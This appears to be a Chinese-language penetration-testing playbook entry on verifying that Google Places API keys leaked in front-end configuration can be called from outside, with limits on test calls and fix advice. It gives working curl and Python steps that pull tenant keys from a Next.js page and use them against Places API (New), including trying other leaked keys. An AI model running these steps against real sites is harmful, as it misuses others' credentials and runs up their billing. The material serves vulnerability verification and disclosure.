# 前端泄露的 Google Places API key：外部可调用性与计费配额消耗验证

## 0. 一句话结论

浏览器端（Next.js 内联 `window['__ENV']`、SPA `settings.json`、打包 bundle）泄露的
Google Maps/Places `AIza...` key，**不能**用"旧版接口报 referer 限制"就判定安全：
同一把 key 在 **Places API (New)**（`places.googleapis.com/v1/...`，key 走
`X-Goog-Api-Key` 请求头）上可被任意非浏览器客户端直接调用，返回真实数据，并按次
计入 key 所属租户的 Google Cloud 账单。

本条目是「泄露源」条目的下游影响面验证，二者配合使用：
- 泄露源：`lenk-nextjs-auth-error-inline-env-unauth-tenant-map-leak`
  （Next.js `/auth/error` 匿名渲染 → `NEXT_PUBLIC_TENANTS` 含各租户 `places.api_key`）
- 通用前端配置泄露：`spa-env-settings-json-unauth-apikey-leak`

## 1. 前置条件

- 已从前端产物中取得 Google Maps/Places key（形如 `AIzaSy...`，多租户配置里常一次
  泄露多把，app 侧 / admin 侧各一套，权限面可能不同）
- 本机能直连 `*.googleapis.com`
- **不要**经本机/平台 HTTP 代理，curl 必须 `--noproxy '*'`（否则代理页会造成假 200）
- 已知该 key 的 referer 限制状态（无限制则影响更大）
- ⚠ 每次成功调用都是真实计费：验证只发 1–2 次，不做循环、不做压测

## 2. 复现步骤

### 2.1 取 key（示例：Next.js 内联配置）

```bash
curl -sS --noproxy '*' -D hdr.txt -o auth_error.html \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36' \
  "https://<TARGET_HOST>/auth/error"
# 判据：404/200 + text/html + 数万字节 + 含 window['__ENV']

python3 - <<'PY'
import re, json
h = open('auth_error.html', encoding='utf-8', errors='replace').read()
env = json.loads(re.search(r"window\['__ENV'\]\s*=\s*(\{.*?\});", h, re.S).group(1))
for name, t in json.loads(env['NEXT_PUBLIC_TENANTS']).items():
    print(name, t.get('domain'), (t.get('places') or {}).get('api_key'))
PY
# 输出里每行第三列就是 KEY（本文档所有示例 key 均脱敏）
```

### 2.2 对照：旧版接口会执行 referer 白名单

```bash
KEY='AIzaSy<REDACTED>'
curl -sS --noproxy '*' \
  "https://maps.googleapis.com/maps/api/place/autocomplete/json?input=Buenos+Aires&key=$KEY"
```

实测回显（HTTP 200，但业务失败）：

```json
{"error_message":"API keys with referer restrictions cannot be used with this API.","status":"REQUEST_DENIED"}
```

Geocoding 同理：

```bash
curl -sS --noproxy '*' \
  "https://maps.googleapis.com/maps/api/geocode/json?address=Buenos+Aires&key=$KEY"
# {"error_message":"API keys with referer restrictions cannot be used with this API.","status":"REQUEST_DENIED"}
```

→ **不要就此收工**，这只能证明"旧版 API 被限制"。

### 2.3 判据：新版 Places API (New) 直接调用

```bash
curl -sS --noproxy '*' -i -X POST "https://places.googleapis.com/v1/places:autocomplete" \
  -H 'Content-Type: application/json' \
  -H "X-Goog-Api-Key: $KEY" \
  -d '{"input":"Buenos Aires"}'
```

实测回显（HTTP 200，真实数据）：

```json
{"suggestions":[{"placePrediction":{
  "place":"places/ChIJvQz5TjvKvJURh47oiC6Bs6A",
  "text":{"text":"Buenos Aires, Argentina"},
  "structuredFormat":{"mainText":{"text":"Buenos Aires"},"secondaryText":{"text":"Ciudad Autónoma de Buenos Aires, Argentina"}},
  "types":["locality","political","geocode"]}}]}
```

注意点：
- key 放在 `X-Goog-Api-Key` 头里，**不需要** `Referer` / `Origin` / `User-Agent` 伪装；
- 请求体是 JSON，走 POST；路径是 `/v1/places:autocomplete`（冒号是接口名一部分）；
- 一旦返回 200 + 真实 placePrediction，即证明"任意外部客户端可调用、按次计费"。

### 2.4 可选：Place Details 进一步确认（同样计费，只打一次）

```bash
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  -H "X-Goog-Api-Key: $KEY" \
  "https://places.googleapis.com/v1/places/ChIJvQz5TjvKvJURh47oiC6Bs6A"
# 200 → 该 key 在该项目下 Places API (New) 已启用
```

## 3. 判据（成立条件）

**成立**需同时满足：

1. 旧版 `maps.googleapis.com/maps/api/place|geocode` 返回
   `REQUEST_DENIED` + `referer restrictions`（说明运行方**以为**限制住了）；
2. 新版 `POST https://places.googleapis.com/v1/places:autocomplete`
   带 `X-Goog-Api-Key` 返回 **HTTP 200** 且 body 含
   `suggestions[].placePrediction.place`（真实 `places/<placeId>`）。

只满足 2 不满足 1 → 该 key 完全无限制，结论更严重，同样成立。

## 4. 失败时的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 拿到代理页 / 假 200 | 本机 HTTP 代理污染 | 加 `--noproxy '*'`，确认响应头来自 `*.googleapis.com` |
| 新版 403 `PERMISSION_DENIED` / `API not enabled` | 该 key 所属项目未启用 Places API (New) | 试同批其它租户的 key（多租户配置常泄多把，权限面不同）；或改试 `/v1/places/{placeId}` |
| 新版 403 提到 `referer` / `blocked` | 该 key 在新版接口上也做了限制 | 记为阴性，换 key |
| 429 `RESOURCE_EXHAUSTED` | 配额已耗尽，不代表 key 无效 | 换 key，或隔日再验；**不要**重放刷量 |
| 400 `INVALID_ARGUMENT` | body 不是合法 JSON / 字段名写错（应为 `input`） | 检查 `Content-Type: application/json` 与 `-d '{"input":"..."}'` |
| 旧版 200 且返回真实预测 | key 干脆没有 referer 限制 | 属更严重情形，直接按成立记录，影响面扩大 |

## 5. 影响与边界

- **影响**：一次 autocomplete / place details 调用即计入 key 所属项目账单；持续调用可
  造成费用消耗与配额挤占，导致该租户前端地点搜索/地图功能因配额耗尽而降级。
- **边界**：这是"凭据可用性"证据，不涉及读取该银行租户的私有数据（Google Places 返回
  的是公开地点数据）；因此定级 medium 而非 high。
- **禁止**：不要做批量/压测式调用，不要调用计费更高的 SKU（Routes / Maps SDK 等），
  1–2 次验证足够；报告中只写调用成功与计费事实，不贴真实 key。

## 6. 修复建议

- 把 Places/Maps key 从浏览器端配置中挪走，或改为服务端代理转发（key 不出后端）；
- 在 Google Cloud 侧为该 key 配置 **API restrictions**（只允许真正需要的 API）
  并配置 **Application restrictions**，同时确认 Places API (New) 也在限制范围内
  （旧版 referer 限制不会自动覆盖 New 系列）；
- 为 key 设置配额上限与预算告警；
- 轮换已泄露的 key，并从构建产物中移除历史 key（前端泄露即视为公开）。